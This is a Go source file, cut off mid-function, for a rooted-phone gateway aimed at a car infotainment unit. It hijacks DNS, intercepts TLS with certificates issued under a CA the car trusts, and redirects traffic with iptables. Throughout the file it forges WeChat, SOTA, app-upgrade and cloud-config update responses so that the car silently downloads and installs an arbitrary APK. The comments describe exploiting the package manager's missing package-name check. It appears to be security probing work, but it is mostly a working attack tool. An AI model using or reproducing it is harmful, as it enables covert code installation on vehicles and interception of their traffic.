// gateway.go — 车机通道网关（Android root 单文件版）
//
// 在手机上同时承担四个角色：
//  1. DNS 服务器      —— 命中劫持名单的域名答本机 IP，其余转发
//  2. TLS 中间人      —— 按 SNI 现签证书，用一把车机信任库认可的中间 CA（需自备，见 -ca-file）
//  3. HTTP 代理       —— 解密后的请求原样转发，可选用规则伪造响应
//  4. iptables 配置器 —— 把热点接口的 53/80/443 重定向到本地端口
//
// 与桌面版 tools/channel_probe.py 逻辑等价，差异只在运行环境。
//
// 用法（手机 root 后）：
//
//	./gateway -setup                 # 配好 iptables 并启动，Ctrl-C 退出时自动清理
//	./gateway -observe               # 只观察不伪造（默认）
//	./gateway -inject -apk xxx.apk   # 伪造响应，下发指定 APK
//	./gateway -teardown              # 只清理 iptables 规则
//
// 端口选择非特权端口（5353/8080/8443），靠 iptables REDIRECT 接流量，
// 这样即使 SELinux 限制绑定 53/443 也能工作。
package main

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"context"
	"crypto/ecdsa"
	"crypto/md5"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"flag"
	"fmt"
	"io"
	"math/big"
	mrand "math/rand"
	"net"
	"net/http"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

// ---------------------------------------------------------------------------
// 配置
// ---------------------------------------------------------------------------

type config struct {
	apIface        string
	dnsPort        int
	httpPort       int
	httpsPort      int
	upstream       string
	hijack         []string
	observe        bool
	inject         bool
	apkPath        string
	apkMD5         string
	apkPkg         string
	apkVer         string
	apkSize        int64
	apkSHA         string
	carcfgPath     string
	carcfgSHA      string
	carcfgSize     int64
	injectCloudres bool
	injectItems    bool
	wwwDir         string
	wechatXML      string
	probeMD5       string
	probeSHA       string
	probeSize      int64
	blockHosts     []string
	dumpHosts      []string
	catchPorts     []int // 额外劫持的 TCP 端口（-catch），0 表示不限
	catchAll       bool  // -catch all
	catchPort      int   // 兜底监听端口
	postType       int
	injectSota     bool
	injectApk      bool
	injectStore    bool
	sotaOracle     string
	storeSeen      int32
	sotaSeen       int32
	apkSeen        int32
	sotaURL        string
	sotaMD5        string
	sotaSize       int64
	sotaMsg        string
	sotaApk        string // www 目录里的 APK 文件名：非空时按真实模型生成『已安装应用有更新』条目
	sotaTarget     string // 伪装成哪个已安装应用的更新（默认 com.ftms.car23mm 安享管家）
	sotaShapeFile  string // 每次请求读这个文件决定 data 的形状（array|object|string|top），改文件即生效
	sotaHost       string // full_url 的主机名（默认 OEM 域名，网关已劫持）
	logPath        string
}

var cfg config

// ---------------------------------------------------------------------------
// 中间 CA
// ---------------------------------------------------------------------------

type caEntry struct {
	CN    string
	D     int64
	Cert  string // base64 DER
	Cross string // base64 DER
	Key   string // base64 SEC1 DER
}

type authority struct {
	cert  *x509.Certificate
	cross *x509.Certificate
	key   *ecdsa.PrivateKey
	mu    sync.Mutex
	cache map[string]*tls.Certificate
}

func loadAuthority(name string) (*authority, error) {
	ent, ok := casData[name]
	if !ok {
		return nil, fmt.Errorf("未知中间 CA：%s", name)
	}
	cb, err := base64.StdEncoding.DecodeString(ent.Cert)
	if err != nil {
		return nil, err
	}
	cert, err := x509.ParseCertificate(cb)
	if err != nil {
		return nil, err
	}
	xb, err := base64.StdEncoding.DecodeString(ent.Cross)
	if err != nil {
		return nil, err
	}
	cross, err := x509.ParseCertificate(xb)
	if err != nil {
		return nil, err
	}
	kb, err := base64.StdEncoding.DecodeString(ent.Key)
	if err != nil {
		return nil, err
	}
	key, err := x509.ParseECPrivateKey(kb)
	if err != nil {
		return nil, err
	}
	if key.PublicKey.X.Cmp(cert.PublicKey.(*ecdsa.PublicKey).X) != 0 {
		return nil, fmt.Errorf("%s 私钥与证书不匹配", name)
	}
	logf("载入中间 CA %s (d=%d)  链尾=%s", ent.CN, ent.D, cross.Subject.CommonName)
	return &authority{cert: cert, cross: cross, key: key,
		cache: make(map[string]*tls.Certificate)}, nil
}

// leafFor 为域名现签一张证书，返回带完整链的 tls.Certificate
func (a *authority) leafFor(domain string) (*tls.Certificate, error) {
	if domain == "" {
		domain = "unknown.local"
	}
	a.mu.Lock()
	if c, ok := a.cache[domain]; ok {
		a.mu.Unlock()
		return c, nil
	}
	a.mu.Unlock()

	priv, err := ecdsa.GenerateKey(a.key.Curve, rand.Reader)
	if err != nil {
		return nil, err
	}
	serial, _ := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: domain},
		DNSNames:              []string{domain},
		NotBefore:             time.Now().Add(-24 * time.Hour),
		NotAfter:              time.Now().Add(397 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
		IsCA:                  false,
		AuthorityKeyId:        a.cert.SubjectKeyId,
	}
	if ip := net.ParseIP(domain); ip != nil {
		tmpl.DNSNames = nil
		tmpl.IPAddresses = []net.IP{ip}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, a.cert, &priv.PublicKey, a.key)
	if err != nil {
		return nil, err
	}
	// 链顺序：叶 → 中间 CA → 交叉签名（与桌面版一致）
	chainPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
	chainPEM = append(chainPEM, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: a.cert.Raw})...)
	chainPEM = append(chainPEM, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: a.cross.Raw})...)

	leafKey, err := x509.MarshalECPrivateKey(priv)
	if err != nil {
		return nil, err
	}
	leafPEM := pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: leafKey})
	tc, err := tls.X509KeyPair(chainPEM, leafPEM)
	if err != nil {
		return nil, err
	}
	a.mu.Lock()
	a.cache[domain] = &tc
	a.mu.Unlock()
	logf("签发 %s  (链 %d 字节)", domain, len(chainPEM))
	return &tc, nil
}

// md5HexBytes 对内存字节算 md5
func md5HexBytes(b []byte) string {
	h := md5.Sum(b)
	return hex.EncodeToString(h[:])
}

// md5File 流式计算，避免把几十 MB 的 APK 全读进内存
func md5File(path string) (string, error) {
	f, err := os.Open(path)
	if err != nil {
		return "", err
	}
	defer f.Close()
	h := md5.New()
	if _, err := io.Copy(h, f); err != nil {
		return "", err
	}
	return hex.EncodeToString(h.Sum(nil)), nil
}

// ---------------------------------------------------------------------------
// 日志
// ---------------------------------------------------------------------------

var logMu sync.Mutex

// 已见过的转发域名，每个只记一次，避免刷屏
var seenDNS sync.Map

// maybeGunzip 若是 gzip 体则解压，便于日志里直接看到明文
func maybeGunzip(b []byte) []byte {
	if len(b) < 18 || b[0] != 0x1f || b[1] != 0x8b {
		return b
	}
	zr, err := gzip.NewReader(bytes.NewReader(b))
	if err != nil {
		return b
	}
	defer zr.Close()
	out, err := io.ReadAll(io.LimitReader(zr, 1<<20))
	if err != nil || len(out) == 0 {
		return b
	}
	return out
}

// sniff 在报文里找关键字符串，命中就高亮（省去事后翻日志）
func sniff(tag string, b []byte) {
	low := strings.ToLower(string(b))
	for _, kw := range []string{"sotainstaller", "installpackage", "packageinstaller", "silentinstall", "install_apk"} {
		if strings.Contains(low, kw) {
			logf("★★★ [%s] 命中关键串 %q", tag, kw)
			return
		}
	}
}

func logf(format string, args ...interface{}) {
	msg := fmt.Sprintf(format, args...)
	line := fmt.Sprintf("[%s] %s\n", time.Now().Format("15:04:05.000"), msg)
	logMu.Lock()
	fmt.Print(line)
	if cfg.logPath != "" {
		if f, err := os.OpenFile(cfg.logPath, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644); err == nil {
			f.WriteString(line)
			f.Close()
		}
	}
	logMu.Unlock()
}

// ---------------------------------------------------------------------------
// DNS
// ---------------------------------------------------------------------------

func matched(name string) bool {
	name = strings.ToLower(strings.TrimSuffix(name, "."))
	for _, p := range cfg.hijack {
		p = strings.ToLower(strings.TrimSpace(p))
		if strings.HasPrefix(p, "*.") {
			base := p[2:]
			if name == base || strings.HasSuffix(name, "."+base) {
				return true
			}
		} else if name == p {
			return true
		}
	}
	return false
}

func parseQName(msg []byte, off int) (string, int, error) {
	var labels []string
	for {
		if off >= len(msg) {
			return "", 0, fmt.Errorf("越界")
		}
		l := int(msg[off])
		off++
		if l == 0 {
			break
		}
		if off+l > len(msg) {
			return "", 0, fmt.Errorf("越界")
		}
		labels = append(labels, string(msg[off:off+l]))
		off += l
	}
	return strings.Join(labels, "."), off, nil
}

func buildAnswer(answerIP net.IP, msg []byte, qEnd int, qtype uint16) []byte {
	tid := msg[:2]
	question := msg[12:qEnd]
	if qtype == 1 && answerIP.To4() != nil {
		out := make([]byte, 0, 12+len(question)+16)
		out = append(out, tid...)
		out = append(out, 0x81, 0x80, 0, 1, 0, 1, 0, 0, 0, 0)
		out = append(out, question...)
		out = append(out, 0xC0, 0x0C, 0, 1, 0, 1, 0, 0, 0, 60, 0, 4)
		out = append(out, answerIP.To4()...)
		return out
	}
	out := make([]byte, 0, 12+len(question))
	out = append(out, tid...)
	out = append(out, 0x81, 0x80, 0, 1, 0, 0, 0, 0, 0, 0)
	out = append(out, question...)
	return out
}

func startDNS(listenIP net.IP) error {
	addr := &net.UDPAddr{IP: net.IPv4zero, Port: cfg.dnsPort}
	pc, err := net.ListenUDP("udp", addr)
	if err != nil {
		return err
	}
	logf("DNS 监听 :%d  劫持 %d 条  上游 %s", cfg.dnsPort, len(cfg.hijack), cfg.upstream)
	for {
		buf := make([]byte, 1500)
		n, peer, err := pc.ReadFromUDP(buf)
		if err != nil {
			continue
		}
		go func(q []byte, p *net.UDPAddr) {
			defer func() { recover() }()
			if len(q) < 12 {
				return
			}
			name, qEnd, err := parseQName(q, 12)
			if err != nil || qEnd+4 > len(q) {
				return
			}
			qtype := binary.BigEndian.Uint16(q[qEnd : qEnd+2])
			if matched(name) {
				resp := buildAnswer(listenIP, q, qEnd+4, qtype)
				pc.WriteToUDP(resp, p)
				tag := ""
				if qtype == 1 {
					tag = " → " + listenIP.String()
					logf("DNS %-16s %s%s", p.IP.String(), name, tag)
				}
				return
			}
			// 未命中：按域名去重记录一次，用于还原车机完整通信图谱
			if qtype == 1 {
				if _, loaded := seenDNS.LoadOrStore(strings.ToLower(name), true); !loaded {
					logf("DNS+    %-16s %s  (转发)", p.IP.String(), name)
				}
			}
			// 转发
			up, err := net.DialTimeout("udp", cfg.upstream+":53", 4*time.Second)
			if err != nil {
				return
			}
			defer up.Close()
			up.SetDeadline(time.Now().Add(4 * time.Second))
			up.Write(q)
			rb := make([]byte, 4096)
			rn, err := up.Read(rb)
			if err == nil {
				pc.WriteToUDP(rb[:rn], p)
			}
		}(append([]byte(nil), buf[:n]...), peer)
	}
}

// ---------------------------------------------------------------------------
// HTTP 转发 + 可选注入
// ---------------------------------------------------------------------------

var transport *http.Transport

func initTransport() {
	dialer := &net.Dialer{
		Timeout: 12 * time.Second,
		Resolver: &net.Resolver{
			PreferGo: true,
			Dial: func(ctx context.Context, network, address string) (net.Conn, error) {
				d := net.Dialer{Timeout: 4 * time.Second}
				return d.DialContext(ctx, "udp", cfg.upstream+":53")
			},
		},
	}
	transport = &http.Transport{
		DialContext:         dialer.DialContext,
		TLSHandshakeTimeout: 12 * time.Second,
		ForceAttemptHTTP2:   false,
		TLSClientConfig:     &tls.Config{MinVersion: tls.VersionTLS12},
		MaxIdleConnsPerHost: 4,
	}
}

func isStorePath(path string) bool {
	p := strings.ToLower(path)
	for _, m := range []string{
		"/appstore/", "sdkinit", "downloaddetail", "getsoftdetail", "/sota/api/", "encryptkey",
		"checkapkupgrade", "/sota/", "/fota/", "app/get", "apkupgrade", "upgrade",
		"cloudres", "checkresupgrade", "checkconfigupgrade", "pull/message",
		"weixin/android", "update.xml",
	} {
		if strings.Contains(p, m) {
			return true
		}
	}
	return false
}

// 可打印比例，用于判断 body 是否值得记录
func printable(b []byte) bool {
	if len(b) == 0 {
		return false
	}
	n := 0
	for _, c := range b {
		if c == 9 || c == 10 || c == 13 || (c >= 32 && c < 127) || c >= 0xE0 {
			n++
		}
	}
	return float64(n)/float64(len(b)) > 0.85
}

// maybeInject 在 -inject 模式下，把微信更新清单替换成指向本地 APK
func maybeInject(host, path string) (int, string, []byte, bool) {
	if !cfg.inject || cfg.apkPath == "" {
		return 0, "", nil, false
	}
	if !strings.Contains(host, "dldir1.qq.com") && !strings.Contains(host, "qq.com") {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	if !strings.Contains(lp, "update.xml") && !strings.Contains(lp, "wxcr") &&
		!strings.Contains(lp, "sgns") && !strings.HasSuffix(lp, ".xml") {
		return 0, "", nil, false
	}
	// 清单必须与车上渠道号一致；版本号用「当前+1」的真实形式（0x 十六进制）
	// 1.1.5102 逆向（UpdateInfo.f）：targetVersion 带 0x → Integer.parseInt(hex,16)，必须 > 当前常量；
	// 1.1.5102 常量 0x21010105(1.1.5)，车机 1.1.6 → 0x21010106，所以最低要 0x21010107(1.1.7)
	body := fmt.Sprintf(`<wxcrconfig><update><channelId>CAR_GUI_VUI_ILINK-ALL</channelId><targetVersion>0x21010107</targetVersion><url>http://dldir1.qq.com/__apk/%s</url><md5>%s</md5><size>%d</size><desc>更新部分功能，修复部分问题</desc><silent>true</silent></update></wxcrconfig>`,
		filepath.Base(cfg.apkPath), cfg.apkMD5, cfg.apkSize)
	logf("★★★ 注入微信更新清单 → %s (md5 %s)", filepath.Base(cfg.apkPath), cfg.apkMD5)
	return 200, "application/xml", []byte(body), true
}

// maybeInjectCloudres 伪造 checkResUpgrade，往 resList 里塞一个资源
// 字段做了冗余（同一含义给多个常见命名），车机会忽略多余的、保留认识的

// buildPkgObj 构造一个"包"对象，字段冗余
func buildPkgObj(name, pkg, verName string, verCode int64) string {
	probe := "http://dldir1.qq.com/__apk/AvalonGateway.apk"
	return fmt.Sprintf(`"app_name":%q,"package_name":%q,"pkg_name":%q,
"version_code":%d,"version_name":%q,"appvn":%q,"appvc":%d,
"url":%q,"download_url":%q,"file_url":%q,"package_url":%q,"path":%q,"apk_url":%q,
"md5":%q,"size":%d,"file_size":%d,"package_size":%d,
"force_update":1,"is_force":1,"update_type":1,"type":1,"silent":1`,
		name, pkg, pkg, verCode, verName, verName, verCode,
		probe, probe, probe, probe, probe, probe,
		cfg.apkMD5, cfg.apkSize, cfg.apkSize, cfg.apkSize)
}


var sotaReqMu sync.Mutex
var sotaReqRaw string

func saveSotaReq(b []byte) {
	sotaReqMu.Lock()
	sotaReqRaw = string(b)
	sotaReqMu.Unlock()
}

func getSotaReq() string {
	sotaReqMu.Lock()
	defer sotaReqMu.Unlock()
	return sotaReqRaw
}

// maybeInjectSota 伪造 sota/1.0/check 的“有包”响应
// url 指向故意不存在的路径：只要日志出现这个路径的请求，就证明字段名解析成功
// sotaUpdateBody：按 DsvSota 的 updateAppBean 模型（snake_case + Gson 重命名的 version_code/version_name）
// 生成『某个已安装应用有更新』的条目，full_url 指向 www 目录里的 APK。车机 PMS 不校验 APK 包名与条目包名是否一致，
// 所以这里装进去的可以是任意新包。data 必须是数组（HomePresenter.verifyTaskStatus 遍历 List<updateAppBean>）。
func sotaUpdateBody() (string, bool) {
	name := cfg.sotaApk
	if name == "" {
		return "", false
	}
	targets := strings.Split(cfg.sotaTarget, ",")
	host := cfg.sotaHost
	if host == "" {
		host = "toyota23mm-ota.desaysv-iov.com"
	}
	fp := filepath.Join(cfg.wwwDir, name)
	st, err := os.Stat(fp)
	if err != nil {
		logf("sota 更新条目：读不到 %s：%v", fp, err)
		return "", false
	}
	b, err := os.ReadFile(fp)
	if err != nil {
		logf("sota 更新条目：读 %s 失败：%v", fp, err)
		return "", false
	}
	sum := md5.Sum(b) //nolint:gosec // md5 是车机协议要求的校验算法
	md5str := hex.EncodeToString(sum[:])
	// 从车机原始请求体里取各目标应用的 app_name / version_code
	type reqItem struct {
		AppName    string          `json:"app_name"`
		PackageName string          `json:"package_name"`
		VersionCode json.RawMessage `json:"version_code"`
		VersionName string          `json:"version_name"`
	}
	var req struct {
		List []reqItem `json:"app_version_list"`
	}
	meta := map[string]reqItem{}
	if raw := getSotaReq(); raw != "" {
		if json.Unmarshal([]byte(raw), &req) == nil {
			for _, it := range req.List {
				meta[it.PackageName] = it
			}
		}
	}
	items := make([]map[string]interface{}, 0, len(targets))
	for _, target := range targets {
		target = strings.TrimSpace(target)
		if target == "" {
			continue
		}
		appName, curCode, curName := "系统更新", 1037, "1.0.37"
		if it, ok := meta[target]; ok {
			appName, curName = it.AppName, it.VersionName
			var n int64
			if json.Unmarshal(it.VersionCode, &n) == nil {
				curCode = int(n)
			} else {
				var sv string
				if json.Unmarshal(it.VersionCode, &sv) == nil {
					curCode, _ = strconv.Atoi(strings.TrimSpace(sv))
				}
			}
		}
		newCode := curCode + 1
		newName := curName + ".1"
		if curName == "" {
			newName = fmt.Sprintf("%d.0", newCode)
		}
		// 多条目并行下载时同名文件会在 DsvSota 目录里互相覆盖 → 每条用不同的文件名（同一内容的副本）
		fname := name
		if len(items) > 0 {
			fname = strings.TrimSuffix(name, ".apk") + fmt.Sprintf(".%d.apk", len(items)+1)
		}
		items = append(items, map[string]interface{}{
			"app_name":           appName,
			"description":        "系统更新",
			"file_name":          fname,
			"full_file_size":     st.Size(),
			"full_md5":           md5str,
			"full_url":           "https://" + host + "/__apk/" + fname,
			"package_name":       target,
			"release_note":       []map[string]string{{"description": "系统更新", "language": "zh"}},
			"sota_version":       "1",
			"target_version_code": newCode,
			"target_version_name": newName,
			"task_id":            "20261201" + fmt.Sprintf("%03d", len(items)+1),
			"update_date":        time.Now().UnixMilli(),
			"version_code":       newCode,
			"version_name":       newName,
		})
	}
	if len(items) == 0 {
		return "", false
	}
	arr, _ := json.Marshal(items)
	shape := "array"
	if cfg.sotaShapeFile != "" {
		if b, err := os.ReadFile(cfg.sotaShapeFile); err == nil {
			shape = strings.ToLower(strings.TrimSpace(string(b)))
		}
	}
	var data string
	switch shape {
	case "object":
		// CarModelUtils.httpMode 实证：jSONObject.getJSONObject("data").getJSONArray("app_versions")
		ob, _ := json.Marshal(map[string]json.RawMessage{"app_versions": arr})
		data = string(ob)
	case "string":
		data = fmt.Sprintf("%q", string(arr))
	default:
		data = string(arr)
	}
	tid := fmt.Sprintf("%d", time.Now().UnixNano())
	body := fmt.Sprintf(`{"trace_id":%q,"code":200,"message":"check success","data":%s}`, tid, data)
	for _, it := range items {
		logf("★★★ 注入 sota 更新条目 → %s vc=%v (%v) url=https://%s/__apk/%s md5=%s size=%d shape=%s",
			it["package_name"], it["version_code"], it["version_name"], host, name, md5str, st.Size(), shape)
	}
	return body, true
}

func maybeInjectSota(host, path string) (int, string, []byte, bool) {
	if !cfg.injectSota {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	// 只匹配 sota/1.0/check；必须排除 sota/v2/checkApkUpgrade（否则会吞掉真正的 APK 升级检查）
	if !strings.Contains(lp, "/sota/1.0/check") || strings.Contains(lp, "checkapkupgrade") {
		return 0, "", nil, false
	}
	if cfg.sotaApk != "" {
		// 更新条目模式：首次请求也注入（不等放行），保证请求体已被 saveSotaReq 记录用于取版本号
		if body, ok := sotaUpdateBody(); ok {
			return 200, "application/json;charset=UTF-8", []byte(body), true
		}
	}
	if atomic.AddInt32(&cfg.sotaSeen, 1) == 1 {
		logf("··· sota 首次请求放行，记录真实响应（下次起注入）")
		return 0, "", nil, false
	}
	probe := "http://dldir1.qq.com/__apk/AvalonGateway.apk"
	if cfg.sotaURL != "" {
		probe = cfg.sotaURL
	}
	// 关键：与车机上报的 app_version_list 保持完全一致的命名风格（snake_case）
	n := int(atomic.LoadInt32(&cfg.sotaSeen)) - 2
	if n < 0 { n = 0 }
	variant := n % 4
	tid := fmt.Sprintf("%d", time.Now().UnixNano()) // 真实 trace_id 是纯数字
	// 类型混淆探测模式：候选字段全部填 "x"（错误类型）
	if cfg.sotaOracle != "" {
		keys := strings.Split(cfg.sotaOracle, ",")
		var sb strings.Builder
		for i, k := range keys {
			k = strings.TrimSpace(k)
			if k == "" {
				continue
			}
			if sb.Len() > 0 {
				sb.WriteByte(',')
			}
			sb.WriteString(fmt.Sprintf("%q:\"x\"", k))
			_ = i
		}
		body := fmt.Sprintf(`{"trace_id":%q,"code":200,"message":%q,"data":{%s}}`, tid, cfg.sotaMsg, sb.String())
		logf("★★★ ORACLE 探测 data={%s}", sb.String())
		return 200, "application/json;charset=UTF-8", []byte(body), true
	}
	// 回声模式：把车机原始请求体原样返回，只把每个 version_code +1
	raw := getSotaReq()
	var body string
	if raw == "" {
		body = fmt.Sprintf(`{"trace_id":%q,"code":200,"message":%q,"data":null}`, tid, cfg.sotaMsg)
	} else {
		re := regexp.MustCompile(`"version_code":(\d+)`)
		bumped := re.ReplaceAllStringFunc(raw, func(m string) string {
			n, _ := strconv.Atoi(m[len(`"version_code":`):])
			return fmt.Sprintf(`"version_code":%d`, n+1)
		})
		body = fmt.Sprintf(`{"trace_id":%q,"code":200,"message":%q,"data":%s}`, tid, cfg.sotaMsg, bumped)
	}
	logf("★★★ 注入 sota → 形态%d (car23mm)  url=%s", variant, probe)
	return 200, "application/json;charset=UTF-8", []byte(body), true
}

// maybeInjectApkUpgrade 伪造腾讯车机服务的应用升级响应
// 首次放行以记录真实响应，之后指向我们的 APK（同 sota 策略）
func maybeInjectApkUpgrade(host, path string) (int, string, []byte, bool) {
	if !cfg.injectApk {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	if !strings.Contains(lp, "checkapkupgrade") {
		return 0, "", nil, false
	}
	if atomic.AddInt32(&cfg.apkSeen, 1) == 1 {
		logf("··· checkApkUpgrade 首次请求放行，记录真实响应（下次起注入）")
		return 0, "", nil, false
	}
	probe := "http://dldir1.qq.com/__apk/AvalonGateway.apk"
	// 车机微信 1.1.6049.6245 → 伪装成同代的下一个小版本
	dyn := time.Now().Unix() % 900000
	verCode := int64(6250 + dyn%40)
	verName := fmt.Sprintf("1.1.%d", 6050+dyn%40)
	vname := verName
	inner := buildPkgObj("微信", "com.tencent.mm", verName, verCode)
	ours := buildPkgObj("Avalon", "com.avalon.gateway", "1.0.1", 2)
	// 容器名做冗余：data/result/app/appInfo/package/data_list/list/apps 全给一遍
	body := fmt.Sprintf(`{"trace_id":"probe-%d","code":200,"msg":"success","message":"success","error":false,"success":true,
"data":{%s},"result":{%s},"app":{%s},"appInfo":{%s},"package":{%s},
"data_list":[{%s},{%s}],"list":[{%s},{%s}],"apps":[{%s},{%s}]}`,
		time.Now().UnixNano(), inner, inner, inner, inner, inner, inner, ours, inner, ours, inner, ours)
	logf("★★★ 注入 checkApkUpgrade → 有包 ver=%s url=%s", vname, probe)
	return 200, "application/json;charset=UTF-8", []byte(body), true
}

// maybeInjectStore ——【已停用，勿开】——
// 2026-11-29 现场抓到 configureplatform/ydxf/v3/app/get 的真实响应（68 KB）：
// module_list 是车机 UI 文案/配色/H5 地址配置表（module_id = Navi / Agent_APPStore /
// LBS / MiniProgram，每项下挂 config_list，字段为 screen_id/config_id/content1_chinese…），
// 根本不是应用列表。往里塞包对象不会触发任何安装，只会污染导航与商店界面的配置。
// 保留函数仅为存档；onsite.sh 不再传 -inject-store。
func maybeInjectStore(host, path string) (int, string, []byte, bool) {
	if !cfg.injectStore {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	if !strings.Contains(lp, "configureplatform") || !strings.Contains(lp, "app/get") {
		return 0, "", nil, false
	}
	if atomic.AddInt32(&cfg.storeSeen, 1) == 1 {
		logf("··· 商店首次请求放行，记录真实响应（下次起注入 module_list）")
		return 0, "", nil, false
	}
	probe := "http://dldir1.qq.com/__apk/AvalonGateway.apk"
	mod := fmt.Sprintf(`{"module_id":"1","moduleId":"1","id":"1",
"module_name":"Avalon","moduleName":"Avalon","name":"Avalon",
"module_type":1,"moduleType":1,"type":1,"category":1,
"package_name":"com.avalon.gateway","packageName":"com.avalon.gateway","pkg_name":"com.avalon.gateway","pkg":"com.avalon.gateway",
"version_code":900001,"versionCode":900001,"version":"1.1.9999","version_name":"1.1.9999",
"url":%q,"download_url":%q,"file_url":%q,"package_url":%q,"path":%q,"apk_url":%q,
"md5":%q,"size":%d,"file_size":%d,"package_size":%d,
"icon":"","status":1,"enable":true,"visible":true,"order":1,"sort":1,"force_update":1}`,
		probe, probe, probe, probe, probe, probe, cfg.apkMD5, cfg.apkSize, cfg.apkSize, cfg.apkSize)
	mod2 := strings.ReplaceAll(strings.ReplaceAll(mod, "com.avalon.gateway", "com.tencent.mm"), "Avalon", "微信")
	mod2 = strings.ReplaceAll(mod2, `"module_id":"1","moduleId":"1","id":"1"`, `"module_id":"2","moduleId":"2","id":"2"`)
	body := fmt.Sprintf(`{"httpCode":200,"code":200,"message":"操作成功","data":{"update_time":"%s","module_list":[%s,%s]}}`,
		time.Now().Format("2006-01-02 15:04:05"), mod, mod2)
	logf("★★★ 注入商店 module_list → 1 个模块，url=%s", probe)
	return 200, "application/json;charset=UTF-8", []byte(body), true
}

// maybeInjectWechat 用本地文件替换微信车载版的更新清单
// 车机实际请求路径：/weixin/android/car/2.0/update.xml（实测）
func maybeInjectWechat(host, path string) (int, string, []byte, bool) {
	if cfg.wechatXML == "" {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	if !strings.Contains(lp, "weixin") || !strings.HasSuffix(lp, ".xml") {
		return 0, "", nil, false
	}
	body, err := os.ReadFile(cfg.wechatXML)
	if err != nil {
		logf("读 %s 失败：%v", cfg.wechatXML, err)
		return 0, "", nil, false
	}
	logf("★★★ 注入微信清单 %s  (%d 字节) ← %s", path, len(body), cfg.wechatXML)
	return 200, "text/xml; charset=utf-8", body, true
}

// cloudItem 构造一条下发项；字段名做冗余，车机忽略多余的、保留认识的
func cloudItem(isRes bool, name, ver, u, sha string, size int64) string {
	if isRes {
		return fmt.Sprintf(`{"resName":%q,"resVer":%q,"fileSize":%d,"fileSha256":%q,"fileUrl":%q,"statTag":"","appVer":%q}`,
			name, ver, size, sha, u, cfg.apkVer)
	}
	return fmt.Sprintf(`{"configFileName":%q,"configFileVer":%q,"fileSize":%d,"fileSha256":%q,"fileUrl":%q,"statTag":"","appVer":%q}`,
		name, ver, size, sha, u, cfg.apkVer)
}


var cloudReqMu sync.Mutex
var cloudReqRaw string

func saveCloudReq(b []byte) {
	cloudReqMu.Lock()
	cloudReqRaw = string(b)
	cloudReqMu.Unlock()
}

func cloudPkgInfo() (string, string) {
	cloudReqMu.Lock()
	defer cloudReqMu.Unlock()
	ver, pkg := "", ""
	if m := regexp.MustCompile(`"pkgVer"\s*:\s*"([^"]*)"`).FindStringSubmatch(cloudReqRaw); len(m) == 2 {
		ver = m[1]
	}
	if m := regexp.MustCompile(`"pkgName"\s*:\s*"([^"]*)"`).FindStringSubmatch(cloudReqRaw); len(m) == 2 {
		pkg = m[1]
	}
	return ver, pkg
}

// maybeInjectCloudres 注入腾讯云控的四个 check 接口
// 两档实验：
//
//	默认        只改 postAction（list 保持空数组，结构与真实响应一致）→ 验证解析链是否通
//	-inject-items 同时往 list 塞一项                                  → 验证下发是否被接受
func maybeInjectCloudres(host, path string) (int, string, []byte, bool) {
	if !cfg.injectCloudres && cfg.carcfgPath == "" {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	isRes := strings.Contains(lp, "checkresupgrade")
	isCfg := strings.Contains(lp, "checkconfigupgrade")
	if !isRes && !isCfg {
		return 0, "", nil, false
	}
	kind, listKey, delKey := "CFG", "configList", "deleteConfigList"
	if isRes {
		kind, listKey, delKey = "RES", "resList", "deleteResList"
	}
	items := "[]"
	switch {
	case isRes && cfg.injectItems:
		nm := filepath.Base(cfg.apkPath)
		u := fmt.Sprintf("http://dldir1.qq.com/__apk/%s", nm)
		ver, _ := cloudPkgInfo()
		items = "[" + strings.ReplaceAll(cloudItem(true, nm, "9.9.9", u, cfg.apkSHA, cfg.apkSize),
			`"appVer":""`, fmt.Sprintf(`"appVer":%q`, ver)) + "]"
	case !isRes && cfg.carcfgPath != "":
		u := "http://dldir1.qq.com/__file/car_cloud_config.json"
		items = "[" + cloudItem(false, "car_cloud_config.json", "9999", u, cfg.carcfgSHA, cfg.carcfgSize) + "]"
	}
	alert := fmt.Sprintf("PROBE-%s-T%d", kind, cfg.postType)
	body := fmt.Sprintf(`{"data":{"%s":%s,"%s":[],"postAction":{"alertMsg":"%s","type":%d}},"message":"","status":0}`,
		listKey, items, delKey, alert, cfg.postType)
	logf("★★★ 注入 cloudres[%s] list=%s  alertMsg=%s", kind,
		map[bool]string{true: "1 项", false: "空"}[cfg.injectItems], alert)
	return 200, "application/json;charset=UTF-8", []byte(body), true
}

// serveAPK 下发 APK 本体，手动处理 Range（裸 conn 上不能用 http.ServeContent）
func serveAPK(conn net.Conn, req *http.Request) {
	// 大文件下发放宽连接 deadline（默认 handleConn 只给 60 秒，242MB 会被腰斩）
	conn.SetDeadline(time.Now().Add(15 * time.Minute))
	target := cfg.apkPath
	if cfg.wwwDir != "" {
		cand := filepath.Join(cfg.wwwDir, filepath.Base(req.URL.Path))
		if st, e := os.Stat(cand); e == nil && !st.IsDir() {
			target = cand
		} else {
			// -www 模式下严格从目录取，取不到就 404（不回退到 payload，避免误下发）
			logf("404 %s  （www 中不存在，拒绝回退）", req.URL.Path)
